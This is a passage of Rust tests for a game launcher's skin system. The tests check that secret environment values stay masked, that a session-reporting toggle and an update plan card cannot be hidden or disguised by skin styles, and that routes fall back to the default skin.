                format!("env.edit {GAME_ID} EXAMPLE_API_TOKEN"),
                format!("env.unset {GAME_ID} EXAMPLE_API_TOKEN"),
            ],
            // The renderer sets it: it can be overridden, not unset.
            vec![format!("env.edit {GAME_ID} PROTON_ENABLE_WAYLAND")],
        ]
    );
}

#[test]
fn a_revealed_row_leaves_an_empty_box_and_never_the_value() {
    let pkg = default_skin();
    let scope = FixtureScope::new();
    let ui = UiState::defaults(&pkg.manifest);
    let binding = Binding {
        scope: &scope,
        ui: &ui,
        mode: Mode::Dark,
        default: None,
    };
    let masked = bind(&pkg, "game", &scope);
    let slot = masked.reveals.first().expect("a secret row");
    assert_eq!(slot.name, "EXAMPLE_API_TOKEN");
    assert_eq!(slot.source, "override");
    let cell = masked.tree.key(slot.cell).expect("a key").to_owned();
    assert_eq!(masked.reveals.len(), 1);

    for (lines, button) in [
        (None, "Stop revealing EXAMPLE_API_TOKEN"),
        (Some(3), "Hide EXAMPLE_API_TOKEN"),
    ] {
        let lists = gogo_skin::Lists {
            reveal: Some(gogo_skin::RevealView {
                cell: cell.clone(),
                lines,
            }),
            ..gogo_skin::Lists::default()
        };
        let b = pkg
            .bind_windowed("game", &binding, &lists)
            .unwrap_or_else(|e| panic!("{e}"));
        let slot = &b.reveals[0];
        let said = |id| b.tree.get(id).and_then(|n| n.a11y.name.clone());
        assert_eq!(said(slot.button).as_deref(), Some(button));
        let expected = lines.map_or("hidden value", |_| "value shown on screen");
        assert_eq!(said(slot.cell).as_deref(), Some(expected));
        if lines.is_some() {
            let node = b.tree.get(slot.cell).expect("the box");
            assert!(matches!(node.kind, Kind::Box), "{:?}", node.kind);
        }
    }
}

#[test]
fn a_skin_only_paints_the_reveal_control_and_the_value() {
    let hostile = "inset 0; margin 40; w 2000; h 2000; padding 900; \
                   opacity 0; offset 500 500; font-size 400; tracking 5";
    let mut f = base();
    let mut extra = String::new();
    for part in ["reveal", "value", "masked"] {
        // The part element's own properties, the strongest a skin has.
        extra.push_str(&format!(
            "style \"evil-{part}\" {{ {hostile}; fill \"#102030\" }}\n"
        ));
    }
    append(&mut f, "styles.kdl", &format!("\n{extra}"));
    rep(
        &mut f,
        "routes/game.kdl",
        r#"part "header" style="env-head""#,
        r#"part "header" style="env-head"
                        part "reveal" style="evil-reveal" inset=0 opacity=0
                        part "value" style="evil-value"
                        part "masked" style="evil-masked""#,
    );
    let pkg = skin("default", f);
    let plain = bind(&default_skin(), "game", &FixtureScope::new());
    let evil = bind(&pkg, "game", &FixtureScope::new());
    let (a, b) = (&plain.reveals[0], &evil.reveals[0]);
    for (own, skinned) in [(a.button, b.button), (a.cell, b.cell)] {
        let own = plain.tree.get(own).expect("a node");
        let skinned = evil.tree.get(skinned).expect("a node");
        assert_eq!(skinned.layout, own.layout);
        assert_eq!(skinned.paint.opacity, 1.0);
        assert_eq!(skinned.paint.offset, (0.0, 0.0));
        assert_ne!(
            skinned.paint.fill, own.paint.fill,
            "its colour is the skin's"
        );
        let focus = skinned.focus_paint.as_ref();
        assert!(focus.is_none_or(|p| p.opacity == 1.0 && p.offset == (0.0, 0.0)));
    }
    assert!(b.size <= 24.0, "{}", b.size);
}

#[test]
fn an_inline_env_table_shows_every_control_and_a_mac_build_has_none() {
    let mut f = base();
    rep(
        &mut f,
        "routes/game.kdl",
        r#"row-actions="menu" title="Environment""#,
        r#"row-actions="inline" title="Environment""#,
    );
    let pkg = skin("default", f);
    let mut scope = FixtureScope::new();
    let names = |b: &Bound| -> Vec<String> {
        table_controls(b)
            .into_iter()
            .map(|(name, _)| name)
            .collect()
    };
    let b = bind(&pkg, "game", &scope);
    assert_eq!(
        names(&b),
        [
            "Add a variable",
            "Edit DXVK_HUD",
            "Unset DXVK_HUD",
            "Reveal EXAMPLE_API_TOKEN",
            "Edit EXAMPLE_API_TOKEN",
            "Unset EXAMPLE_API_TOKEN",
            "Edit PROTON_ENABLE_WAYLAND",
        ]
    );
    scope.set_in_call("game", GAME_ID, "lane", Value::str("mac_app"));
    let b = bind(&pkg, "game", &scope);
    assert_eq!(names(&b), [""; 0]);
    assert!(b.reveals.is_empty());
    assert!(
        table_texts(&b).contains(&"EXAMPLE_API_TOKEN".to_owned()),
        "its rows are still there"
    );
    scope.set_in_call("game", GAME_ID, "lane", Value::str("linux_app"));
    scope.set_field("app", "os", Value::str("mac"));
    let b = bind(&pkg, "game", &scope);
    assert!(names(&b).is_empty() && b.reveals.is_empty());
}

#[test]
fn a_row_with_a_name_no_variable_can_have_says_why_and_offers_only_remove() {
    let stored = gogo_contract::actions::stored_key("\u{410}PI_KEY");
    let row = |name: &str, own: bool, source: &str, stray: bool, stored: &str, value: Value| {
        let fields = [
            ("name", Value::str(name)),
            ("value", value),
            ("source", Value::str(source)),
            ("locked", Value::Bool(stray)),
            ("own", Value::Bool(own)),
            ("stray", Value::Bool(stray)),
            ("stored", Value::str(stored)),
        ];
        Value::Map(fields.map(|(k, v)| (k.to_owned(), v)).into())
    };
    let mut f = base();
    rep(
        &mut f,
        "routes/game.kdl",
        r#"row-actions="menu" title="Environment""#,
        r#"row-actions="inline" title="Environment""#,
    );
    let pkg = skin("default", f);
    let mut scope = FixtureScope::new();
    let rows = Value::List(vec![
        row(
            "\\u{410}PI_KEY",
            false,
            "override",
            true,
            &stored,
            Value::str("CANARY-value"),
        ),
        // A masked value, so a Reveal would be offered on a valid name.
        row("A\\u{20}B", false, "compat", true, "", Value::Masked),
        // In the user's layer, but a name over the removable size: no stored name.
        row(
            "\\u{410}\\u{410}",
            false,
            "override",
            true,
            "",
            Value::str("1"),
        ),
        row("API_KEY", true, "override", false, "", Value::str("1")),
    ]);
    scope.set_call("game.env", GAME_ID, rows);
    let b = bind(&pkg, "game", &scope);
    // Remove, by the stored name, on the one the user's layer sets; nothing at all on
    // the one another layer sets; Edit and Unset where the name is valid.
    let controls = table_controls(&b);
    let named: Vec<&str> = controls.iter().map(|(n, _)| n.as_str()).collect();
    assert_eq!(
        named,
        [
            "Add a variable",
            "Remove \\u{410}PI_KEY",
            "Edit API_KEY",
            "Unset API_KEY"
        ]
    );
    let remove = controls[1].1.as_ref().expect("a call");
    assert_eq!(remove, &format!("env.remove {GAME_ID} {stored}"));
    // Where nothing can be changed, none of them is said to be removable.
    scope.set_field("app", "os", Value::str("mac"));
    let mac = table_texts(&bind(&pkg, "game", &scope)).join("\n");
    assert!(!mac.contains("Remove takes it away"), "{mac}");
    // The reason, with where the other one comes from, and no value anywhere.
    let texts = table_texts(&b).join("\n");
    assert!(texts.contains("Remove takes it away"), "{texts}");
    assert!(texts.contains("Set by: Compatibility."), "{texts}");
    assert!(
        texts.contains("can't be removed here: edit the settings file by hand."),
        "{texts}"
    );
    assert_eq!(
        texts.matches("can't be edited or revealed").count(),
        3,
        "{texts}"
    );
}

#[test]
fn a_variable_named_like_a_part_of_the_table_has_its_own_row() {
    let row = |name: &str| {
        let fields = [
            ("name", Value::str(name)),
            ("value", Value::str("1")),
            ("source", Value::str("override")),
        ];
        Value::Map(fields.map(|(k, v)| (k.to_owned(), v)).into())
    };
    let mut scope = FixtureScope::new();
    let rows = Value::List(vec![row("header"), row("note")]);
    scope.set_call("game.env", GAME_ID, rows);
    let b = bind(&default_skin(), "game", &scope);
    let texts = table_texts(&b);
    assert!(texts.contains(&"header".to_owned()), "{texts:?}");
    assert!(texts.contains(&"note".to_owned()), "{texts:?}");
}

#[test]
fn an_empty_env_table_says_so_and_takes_the_skins_part_styles() {
    let mut f = base();
    append(
        &mut f,
        "styles.kdl",
        "\nstyle \"env-table.title\" { family \"JetBrains Mono\" }\n",
    );
    let pkg = skin("default", f);
    let mut scope = FixtureScope::new();
    scope.set_call("game.env", GAME_ID, Value::List(Vec::new()));
    let b = bind(&pkg, "game", &scope);
    assert_eq!(table_texts(&b), ["ENVIRONMENT", "Add", "No variables set"]);
    let tracked = b.tree.iter().any(|id| {
        matches!(
            b.tree.get(id).map(|n| &n.kind),
            Some(Kind::Text { text, style }) if text == "ENVIRONMENT" && &*style.family == "JetBrains Mono"
        )
    });
    assert!(tracked, "the `env-table.title` style applies");
    scope.set_call("game.env", GAME_ID, Value::Null);
    let b = bind(&pkg, "game", &scope);
    assert_eq!(table_texts(&b), ["ENVIRONMENT", "Add", "Nothing to show"]);
}

// ---- the setting toggle ----

/// The texts under the `setting-toggle` slot.
fn toggle_texts(b: &Bound) -> Vec<String> {
    let w = b
        .widgets
        .iter()
        .find(|w| w.widget.name == "setting-toggle")
        .expect("a setting-toggle");
    b.tree
        .iter()
        .filter_map(|id| {
            let node = b.tree.get(id)?;
            match (&node.kind, node.drawn_by) {
                (Kind::Text { text, .. }, DrawnBy::App(p)) if p.widget == w.id => {
                    Some(text.clone())
                }
                _ => None,
            }
        })
        .collect()
}

/// The `settings` source with reporting `on`.
fn reporting(on: bool) -> FixtureScope {
    let mut scope = FixtureScope::new();
    let Some(Value::List(mut rows)) = scope.var("settings").cloned() else {
        panic!("no settings");
    };
    for row in &mut rows {
        if let Value::Map(m) = row
            && m.get("key") == Some(&Value::str("gameplay.report_sessions"))
        {
            m.insert("value".into(), Value::Bool(on));
        }
    }
    scope.set_var("settings", Value::List(rows));
    scope
}

#[test]
fn the_setting_toggle_says_the_apps_words_and_the_settings_state() {
    let pkg = default_skin();
    for on in [false, true] {
        let b = bind(&pkg, "settings", &reporting(on));
        assert_eq!(
            toggle_texts(&b),
            [
                "Report play sessions to GOG",
                if on { "On" } else { "Off" },
                "Off: GOG's total still shows here; sessions played while this is off are never sent."
            ]
        );
        assert_eq!(b.toggles.len(), 1);
        let slot = &b.toggles[0];
        assert_eq!((slot.key, slot.on), ("gameplay.report_sessions", on));
        let switch = b.tree.get(slot.switch).expect("the switch");
        assert_eq!(switch.a11y.role, gogo_skin::ir::Role::Switch);
        assert_eq!(switch.a11y.checked, Some(on));
        assert!(switch.a11y.focusable);
        // The app takes the press: nothing in the skin's table runs it.
        assert!(switch.action.is_none());
        assert!(
            b.actions
                .iter()
                .all(|(_, c)| c.spec.name != "settings.set_app"),
            "settings.set_app is never in the action table"
        );
    }
}

/// The `settings` source of a system that does not offer reporting: no row for it.
fn no_reporting() -> FixtureScope {
    let mut scope = FixtureScope::new();
    let Some(Value::List(mut rows)) = scope.var("settings").cloned() else {
        panic!("no settings");
    };
    rows.retain(|row| {
        !matches!(row, Value::Map(m)
            if m.get("key") == Some(&Value::str("gameplay.report_sessions")))
    });
    scope.set_var("settings", Value::List(rows));
    scope
}

#[test]
fn a_setting_toggle_without_its_row_is_left_out() {
    // A skin that places the widget with no `when` of its own gets no node for it.
    let mut files = base();
    rep(
        &mut files,
        "routes/settings.kdl",
        " when=\"{sessions}\"",
        "",
    );
    let pkg = skin("default", files);
    let without = bind(&pkg, "settings", &no_reporting());
    assert!(without.toggles.is_empty());
    assert!(
        without
            .widgets
            .iter()
            .all(|w| w.widget.name != "setting-toggle")
    );
}

#[test]
fn the_built_in_skins_drop_the_play_sessions_panel_without_the_row() {
    let said = |b: &Bound, what: &str| {
        b.tree.iter().any(|id| {
            matches!(&b.tree.get(id).map(|n| &n.kind),
                Some(Kind::Text { text, .. })
                    if text.to_lowercase().contains(&what.to_lowercase()))
        })
    };
    for built_in in gogo_skins::builtin() {
        let pkg = SkinPackage::from_files(built_in.name, built_in.to_files())
            .unwrap_or_else(|r| panic!("{r}"));
        let with = bind(&pkg, "settings", &reporting(false));
        assert!(said(&with, "Play sessions"));
        assert!(said(&with, "Report play sessions to GOG"));
        let without = bind(&pkg, "settings", &no_reporting());
        assert!(without.toggles.is_empty());
        for what in ["Play sessions", "report_sessions"] {
            assert!(!said(&without, what), "{what}");
        }
    }
}

/// The switch's track: the `switch` part under the switch, which is the whole line.
fn track(b: &Bound) -> &gogo_skin::ir::Node {
    let line = b.toggles[0].switch;
    let id = b
        .tree
        .children(line)
        .iter()
        .copied()
        .find(|&c| b.tree.key(c).is_some_and(|k| k.ends_with("/switch")))
        .expect("the track");
    b.tree.get(id).expect("the track")
}

#[test]
fn a_skin_style_cannot_move_or_size_the_switch() {
    let mut f = gogo_skins::default().to_files();
    append(
        &mut f,
        "styles.kdl",
        "\nstyle \"setting-toggle.switch\" { w 2000; h 2000 }\n",
    );
    let b = bind(&skin("default", f), "settings", &reporting(false));
    let track = track(&b);
    assert_eq!(track.layout.width, gogo_skin::ir::Dim::Px(34.0));
    assert_eq!(track.layout.height, gogo_skin::ir::Dim::Px(18.0));
}

#[test]
fn the_switch_is_the_line_its_label_names_and_at_least_24_px_tall() {
    let b = bind(&default_skin(), "settings", &reporting(false));
    let line = b.toggles[0].switch;
    let node = b.tree.get(line).expect("the switch");
    assert_eq!(node.layout.min_height, gogo_skin::ir::Dim::Px(24.0));
    assert_eq!(
        node.a11y.name.as_deref(),
        Some("Report play sessions to GOG")
    );
    // A press on the label is a press on the switch.
    let label = b
        .tree
        .children(line)
        .iter()
        .find(|&&c| {
            matches!(&b.tree.get(c).map(|n| &n.kind),
                Some(Kind::Text { text, .. }) if text == "Report play sessions to GOG")
        })
        .copied();
    assert!(label.is_some(), "the label is in the switch");
    assert!(b.look_fallbacks.is_empty());
}

/// The default skin with `style` added, bound on the settings page.
fn styled_toggle(style: &str) -> (SkinPackage, Bound) {
    let mut f = gogo_skins::default().to_files();
    append(&mut f, "styles.kdl", &format!("\n{style}\n"));
    let pkg = skin("default", f);
    let b = bind(&pkg, "settings", &reporting(true));
    (pkg, b)
}

#[test]
fn a_skin_look_that_would_disguise_the_switch_falls_back_to_the_apps_own() {
    let text_colour = |b: &Bound, said: &str| {
        b.tree.iter().find_map(|id| match &b.tree.get(id)?.kind {
            Kind::Text { text, style } if text == said => Some(style.color),
            _ => None,
        })
    };
    // The app's own look: black on white.
    let own = Some(gogo_skin::ir::Color::BLACK);
    for style in [
        // A label nobody can see.
        "style \"setting-toggle.label\" { color \"#ffffff00\" }",
        // A hint too faint to read.
        "style \"setting-toggle.hint\" { opacity 0.3 }",
        // Text in the colour of what it is on.
        "style \"setting-toggle.label\" { color \"#ffffff\"; fill \"#fefefe\" }",
        // Moved off its place, or pulled over another part.
        "style \"setting-toggle.frame\" { offset 0 400 }",
        "style \"setting-toggle.label\" { margin -40 0 0 0 }",
        // A knob in the colour of the track.
        "style \"setting-toggle.switch\" { fill \"#202020\"; color \"#202020\" }",
        // Effects drawn between the fill and the text, in the text's colour.
        "style \"setting-toggle.frame\" { inner-shadow 0 0 60 \"#ececee\" }",
        "style \"setting-toggle.label\" { reflection 90 1 }",
    ] {
        let (pkg, b) = styled_toggle(style);
        let keys: Vec<&str> = b.look_fallbacks.iter().map(|f| f.key.as_str()).collect();
        assert_eq!(keys, ["gameplay.report_sessions"], "{style}");
        assert_eq!(b.toggles.len(), 1, "{style}: the switch is still there");
        assert_eq!(
            text_colour(&b, "Report play sessions to GOG"),
            own,
            "{style}: the label is in the app's own look"
        );
        assert!(
            pkg.report()
                .warnings()
                .any(|f| f.code == gogo_skin::Code::ToggleLookFallback),
            "{style}: the loader's report warns"
        );
    }
}

#[test]
fn text_too_small_for_the_switch_is_made_big_enough() {
    let (_, b) = styled_toggle("style \"setting-toggle.hint\" { font-size 6 }");
    assert!(b.look_fallbacks.is_empty());
    let sizes: Vec<f32> = b
        .tree
        .iter()
        .filter_map(|id| match &b.tree.get(id)?.kind {
            Kind::Text { text, style } if text.starts_with("Off") || text.starts_with("On") => {
                Some(style.size)
            }
            _ => None,
        })
        .collect();
    assert!(
        !sizes.is_empty() && sizes.iter().all(|s| *s >= 11.0),
        "{sizes:?}"
    );
}

#[test]
fn only_the_toggles_frame_casts_a_shadow_and_never_onto_its_own_parts() {
    let (_, b) = styled_toggle(
        "style \"setting-toggle.hint\" { shadow 0 -16 0 \"#000000\" }\n\
         style \"setting-toggle.label\" { shadow 0 16 0 \"#000000\" }\n\
         style \"setting-toggle.frame\" { shadow 0 4 8 \"#000000\" }",
    );
    let line = b.toggles[0].switch;
    let frame = b.tree.parent(line).expect("the frame");
    let shadows = |id: NodeId| {
        b.tree.get(id).map_or(0, |n| {
            n.paint
                .effects
                .iter()
                .filter(|e| matches!(e, gogo_skin::ir::Effect::Shadow { .. }))
                .count()
        })
    };
    assert_eq!(shadows(frame), 1, "the root keeps its own");
    let mut todo = b.tree.children(frame).to_vec();
    while let Some(id) = todo.pop() {
        assert_eq!(shadows(id), 0, "{:?}", b.tree.key(id));
        todo.extend_from_slice(b.tree.children(id));
    }
}

#[test]
fn a_skin_variable_never_stands_in_for_the_settings_source() {
    // A `let` the loader would refuse, renamed after the load: the switch still reads
    // the app's data, not the skin's list with no row in it.
    let mut f = gogo_skins::default().to_files();
    rep(
        &mut f,
        "routes/settings.kdl",
        "        setting-toggle ",
        "        let sett=\"{settings | take 0}\"\n        setting-toggle ",
    );
    let mut pkg = skin("default", f);
    fn rename(nodes: &mut [gogo_skin::Node]) -> bool {
        nodes.iter_mut().any(|n| {
            if n.name == "let"
                && let Some(p) = n.props.iter_mut().find(|p| p.name == "sett")
            {
                p.name = "settings".to_owned();
                return true;
            }
            rename(&mut n.children)
        })
    }
    let route = pkg.routes.get_mut("settings").expect("the settings route");
    assert!(rename(&mut route.children));
    let b = bind(&pkg, "settings", &reporting(true));
    assert_eq!(b.toggles.len(), 1);
    assert!(b.toggles[0].on);
}

// ---- the inline plan card ----

#[test]
fn every_built_in_skins_plan_card_words_are_in_its_own_colours() {
    use gogo_skin::ir::Color;
    let rgb = |hex: u32| {
        let [_, r, g, b] = hex.to_be_bytes();
        Color([r, g, b, 255])
    };
    // The warning colour of each skin, dark then light. Slab's card is the warning yellow in
    // both modes, so its warning words are its dark ink in both.
    for (skin, warn) in [
        (gogo_skins::default(), [0x00e8_b95a, 0x0074_4c00]),
        (gogo_skins::INSTRUMENT, [0x00ff_b547, 0x00ff_b547]),
        (gogo_skins::SLAB, [0x000e_0e10, 0x000e_0e10]),
    ] {
        let package =
            SkinPackage::from_files(skin.name, skin.to_files()).unwrap_or_else(|e| panic!("{e:?}"));
        for (mode, warn) in [(Mode::Dark, warn[0]), (Mode::Light, warn[1])] {
            let view = gogo_skin::PlanView {
                destructive: true,
                ..a_plan(1)
            };
            let b = with_plan_on(&package, "updates", mode, Some(view));
            let texts = card_texts(&b);
            let colour = |start: &str| {
                let found = texts.iter().find(|(t, _)| t.starts_with(start));
                found.unwrap_or_else(|| panic!("no {start}")).1.color
            };
            let at = format!("{} {mode:?}", skin.name);
            assert_eq!(colour("This replaces data."), rgb(warn), "{at}");
            assert_eq!(colour("Warning: "), rgb(warn), "{at}");
            // The fallback for a card that can't be read is black on white.
            for plain in ["To download:", "Nothing changes"] {
                assert_ne!(colour(plain), BLACK, "{at}: {plain}");
            }
        }
    }
}

#[test]
fn a_destructive_plan_that_can_be_undone_says_what_it_replaces() {
    let view = gogo_skin::PlanView {
        destructive: true,
        ..a_plan(1)
    };
    let b = with_plan(&default_skin(), Some(view));
    let said = lower(&b);
    assert!(
        said.iter()
            .any(|t| t == "this replaces data. it can be undone.")
    );
    assert!(!said.iter().any(|t| t == "this can be undone."));
}

#[test]
fn the_inline_card_has_cancel_before_confirm() {
    let b = with_plan(&default_skin(), Some(a_plan(1)));
    let slot = &b.plans[0];
    let order = b.tree.focus_order();
    let at = |node| order.iter().position(|&n| Some(n) == node);
    assert!(at(slot.cancel) < at(slot.confirm), "{order:?}");
}

fn a_plan(steps: usize) -> gogo_skin::PlanView {
    gogo_skin::PlanView {
        title: "Update to 1.5.0?".to_owned(),
        verb: "Update".to_owned(),
        badge: None,
        steps: (1..=steps).map(|i| format!("Step {i}")).collect(),
        totals: Some("To download: 1 MB".to_owned()),
        warnings: vec!["Saves are kept".to_owned()],
        reversible: true,
        destructive: false,
        subject: "Example Game".to_owned(),
        changed: false,
        serial: 1,
    }
}

/// The game route of `pkg` with `view` ready for its plan card.
fn with_plan(pkg: &SkinPackage, view: Option<gogo_skin::PlanView>) -> Bound {
    with_plan_on(pkg, "game", Mode::Dark, view)
}

fn with_plan_on(
    pkg: &SkinPackage,
    route: &str,
    mode: Mode,
    view: Option<gogo_skin::PlanView>,
) -> Bound {
    let scope = FixtureScope::new();
    let key = bind(pkg, route, &scope).plans[0].key.clone();
    let mut lists = gogo_skin::Lists {
        height: 600.0,
        ..gogo_skin::Lists::default()
    };
    lists.plans.extend(view.map(|v| (key, v)));
    let ui = UiState::defaults(&pkg.manifest);
    let binding = Binding {
        scope: &scope,
        ui: &ui,
        mode,
        default: None,
    };
    pkg.bind_windowed(route, &binding, &lists)
        .unwrap_or_else(|e| panic!("{e}"))
}

fn lower(b: &Bound) -> Vec<String> {
    texts(&b.tree).iter().map(|t| t.to_lowercase()).collect()
}

#[test]
fn an_inline_plan_card_is_a_slot_until_a_plan_is_ready_and_then_the_card() {
    let pkg = default_skin();
    let b = with_plan(&pkg, None);
    let slot = &b.plans[0];
    assert!(slot.action.is_some() && slot.confirm.is_none() && slot.cancel.is_none());
    assert!(!lower(&b).iter().any(|t| t.contains("nothing changes")));

    let b = with_plan(&pkg, Some(a_plan(2)));
    let slot = &b.plans[0];
    let (confirm, cancel) = (slot.confirm.expect("confirm"), slot.cancel.expect("cancel"));
    let lines = lower(&b);
    for want in [
        "update to 1.5.0?",
        "1. step 1",
        "2. step 2",
        "to download: 1 mb",
        "warning: saves are kept",
        "this can be undone.",
        "nothing changes until you confirm.",
    ] {
        assert!(lines.iter().any(|t| t == want), "{want} in {lines:?}");
    }
    for (node, name) in [
        (confirm, "Update: Update to 1.5.0?"),
        (cancel, "Cancel: Update to 1.5.0?"),
    ] {
        let n = b.tree.get(node).expect("a control");
        assert!(n.a11y.focusable);
        assert_eq!(n.a11y.name.as_deref(), Some(name));
        // The app answers it, so the skin's tree holds no action for it.
        assert!(n.action.is_none());
    }
    b.tree.validate().expect("a valid tree");
}

#[test]
fn a_plan_with_more_steps_than_the_card_holds_shows_no_card() {
    let pkg = default_skin();
    let b = with_plan(&pkg, Some(a_plan(gogo_skin::MAX_STEPS)));
    assert!(b.plans[0].confirm.is_some());
    let b = with_plan(&pkg, Some(a_plan(gogo_skin::MAX_STEPS + 1)));
    assert!(b.plans[0].confirm.is_none());
    assert!(!lower(&b).iter().any(|t| t.contains("nothing changes")));
}

#[test]
fn the_card_takes_the_skins_variants_and_part_styles() {
    let mut f = base();
    rep(&mut f, GAME, "labels=\"verb\"", "labels=\"generic\"");
    rep(&mut f, GAME, "markers=\"number\"", "markers=\"arrow\"");
    append(
        &mut f,
        "styles.kdl",
        "\nstyle \"plan-card.title\" { family \"JetBrains Mono\" }\n",
    );
    let pkg = skin("default", f);
    let b = with_plan(&pkg, Some(a_plan(1)));
    let lines = lower(&b);
    assert!(lines.contains(&"\u{2192} step 1".to_owned()), "{lines:?}");
    let confirm = b.plans[0].confirm.expect("confirm");
    let name = b.tree.get(confirm).and_then(|n| n.a11y.name.clone());
    assert_eq!(name.as_deref(), Some("Confirm: Update to 1.5.0?"));
    let styled = b.tree.iter().any(|id| {
        matches!(
            b.tree.get(id).map(|n| &n.kind),
            Some(Kind::Text { text, style })
                if text.eq_ignore_ascii_case("Update to 1.5.0?") && &*style.family == "JetBrains Mono"
        )
    });
    assert!(styled, "the `plan-card.title` style applies");
}

#[test]
fn a_skin_cannot_shrink_fade_or_move_the_cards_parts_below_s7() {
    use gogo_skin::ir::Dim;
    let mut f = base();
    append(
        &mut f,
        "styles.kdl",
        "\nstyle \"plan-card.confirm\" { w 2; h 2; min-w 0; min-h 0; max-w 2; max-h 2; \
         opacity 0.1; font-size 4; offset 500 500 }\n\
         style \"plan-card.frame\" { min-w 10; w 10 }\n\
         style \"plan-card.step\" { font-size 5 }\n",
    );
    let pkg = skin("default", f);
    let b = with_plan(&pkg, Some(a_plan(1)));
    let confirm = b
        .tree
        .get(b.plans[0].confirm.expect("confirm"))
        .expect("node");
    assert_eq!(confirm.layout.min_width, Dim::Px(24.0));
    assert_eq!(confirm.layout.min_height, Dim::Px(24.0));
    assert_eq!(confirm.layout.max_width, Dim::Auto);
    assert_eq!(confirm.paint.opacity, 1.0);
    assert_eq!(confirm.paint.offset, (0.0, 0.0));
    let frame = b
        .tree
        .by_key(&format!("{}/frame", b.plans[0].key))
        .expect("frame");
    assert_eq!(
        b.tree.get(frame).expect("node").layout.min_width,
        Dim::Px(280.0)
    );
    let small = b.tree.iter().any(|id| {
        matches!(
            b.tree.get(id).map(|n| &n.kind),
            Some(Kind::Text { style, .. }) if style.size < 11.0
        )
    });
    assert!(!small, "no text of the card is under 11 px");
}

#[test]
fn an_app_widget_is_a_slot_for_the_app_with_the_skins_choices() {
    let pkg = default_skin();
    let b = bind(&pkg, "game", &FixtureScope::new());
    let plan = b
        .widgets
        .iter()
        .find(|w| w.widget.name == "plan-card")
        .unwrap();
    let node = b.tree.get(plan.node).unwrap();
    assert!(matches!(node.drawn_by, DrawnBy::App(p) if p.part.is_none()));
    assert_eq!(node.name.as_deref(), Some("plan"));
    assert!(
        plan.variants
            .iter()
            .any(|(v, x)| v.name == "layout" && *x == "stacked")
    );
    assert!(
        plan.variants
            .iter()
            .any(|(v, x)| v.name == "density" && *x == "full")
    );
    assert_eq!(format!("{:?}", plan.placement), "Some(Inline)");
    let action = b.actions.get(plan.action.unwrap()).unwrap();
    assert_eq!(action.spec.name, "game.update");
    let parts: Vec<&str> = plan.parts.iter().map(|p| p.part.name).collect();
    assert_eq!(
        parts,
        [
            "frame", "title", "badge", "step", "warning", "confirm", "cancel"
        ]
    );
    let frame = &plan.parts[0];
    assert!(frame.set.contains(&"fill".to_owned()));
    assert!(!frame.hidden);
    let env = b
        .widgets
        .iter()
        .find(|w| w.widget.name == "env-table")
        .unwrap();
    assert!(
        env.props
            .iter()
            .any(|(k, v)| k == "game" && v.display() == "1")
    );
}

#[test]
fn a_part_that_cannot_be_hidden_is_not_drawn_hidden() {
    // S5: the loader refuses the skin; the binder refuses a tree that got past it.
    let mut pkg = default_skin();
    let game = pkg.routes.get_mut("game").unwrap();
    fn walk(nodes: &mut [gogo_skin::Node]) -> bool {
        for n in nodes {
            if n.name == "part" && n.plain_arg(0) == Some("confirm") {
                let mut p = n.props[0].clone();
                p.name = "hidden".to_owned();
                p.arg.val = gogo_skin::Val::Bool(true);
                n.props.push(p);
                return true;
            }
            if walk(&mut n.children) {
                return true;
            }
        }
        false
    }
    assert!(walk(&mut game.children));
    let scope = FixtureScope::new();
    let ui = UiState::defaults(&pkg.manifest);
    let err = bind_in(&pkg, "game", &scope, &ui).unwrap_err();
    assert!(
        matches!(err.kind(), BindErrorKind::HiddenPart { .. }),
        "{err}"
    );
}

// ---- fallback and borrowing ----

fn with_default<'a>(
    other: &'a SkinPackage,
    default: &'a SkinPackage,
    scope: &'a FixtureScope,
    ui: &'a UiState,
    dui: &'a UiState,
) -> (&'a SkinPackage, Binding<'a>) {
    let _ = other;
    (
        other,
        Binding {
            scope,
            ui,
            mode: Mode::Dark,
            default: Some(DefaultSkin {
                skin: default,
                ui: dui,
            }),
        },
    )
}

#[test]
fn a_route_that_failed_to_load_is_the_default_skins_with_the_active_tokens() {
    let default = default_skin();
    let mut f = base();
    rep(&mut f, GAME, "icon=\"play\"", "icon=\"plai\"");
    rep(
        &mut f,
        "tokens.kdl",
        "primary \"#3b62c4\"",
        "primary \"#ff0000\"",
    );
    let other = skin_loose("other", f);
    assert!(!other.routes.contains_key("game"), "the route did not load");
    let scope = FixtureScope::new();
    let (ui, dui) = (
        UiState::defaults(&other.manifest),
        UiState::defaults(&default.manifest),
    );
    let (other, b) = with_default(&other, &default, &scope, &ui, &dui);

    // Without fallback the route is missing.
    let err = other.bind("shell", &b).unwrap_err();
    assert_eq!(err.route(), "shell");
    assert!(matches!(err.kind(), BindErrorKind::Missing(_)));

    let bound = other.bind_with_fallback("shell", &b).unwrap();
    assert_eq!(bound.fallbacks.len(), 1);
    assert_eq!(bound.fallbacks[0].route, "game");
    assert!(matches!(bound.fallbacks[0].why, FallbackWhy::FailedToLoad));
    // The page is the shell of the active skin around the default skin's game route, and
    // the button is drawn with the active skin's own colour for it.
    let play = bound.tree.get(bound.tree.by_name("play").unwrap()).unwrap();
    assert!(matches!(&play.paint.fill, Some(Fill::Solid(c)) if c.0 == [255, 0, 0, 255]));
}

#[test]
fn a_route_the_skin_does_not_cover_is_the_default_skins() {
    let default = default_skin();
    let mut f = base();
    rm(&mut f, GAME);
    rep(
        &mut f,
        "skin.kdl",
        "routes \"shell\" \"game\"",
        "routes \"shell\"",
    );
    let other = skin("other", f);
    let scope = FixtureScope::new();
    let (ui, dui) = (
        UiState::defaults(&other.manifest),
        UiState::defaults(&default.manifest),
    );
    let (other, b) = with_default(&other, &default, &scope, &ui, &dui);
    let bound = other.bind_with_fallback("shell", &b).unwrap();
    assert!(matches!(bound.fallbacks[0].why, FallbackWhy::NotCovered));
    assert!(bound.tree.by_name("play").is_some());
    // Asked for by name, the route is the default skin's whole.
    let bound = other.bind_with_fallback("game", &b).unwrap();
    assert_eq!(bound.fallbacks.len(), 1);
    assert!(bound.tree.by_name("play").is_some());
}

#[test]
fn a_route_whose_binding_fails_falls_back_and_says_where() {
    let default = default_skin();
    let mut f = base();
    game_insert(&mut f, "text \"to {g.update.to}\" id=\"to\"");
    let other = skin("other", f.clone());
    let mut scope = FixtureScope::new();
    let (ui, dui) = (
        UiState::defaults(&other.manifest),
        UiState::defaults(&default.manifest),
    );
    // With an update the field is there.
    {
        let (other, b) = with_default(&other, &default, &scope, &ui, &dui);
        let bound = other.bind_with_fallback("shell", &b).unwrap();
        assert!(bound.fallbacks.is_empty());
        assert!(bound.tree.by_name("to").is_some());
    }
    // Without, `g.update.to` has no field of a null: the route fails.
    let Value::Map(mut g) = call(&scope, "game") else {
        panic!("not a record")
    };
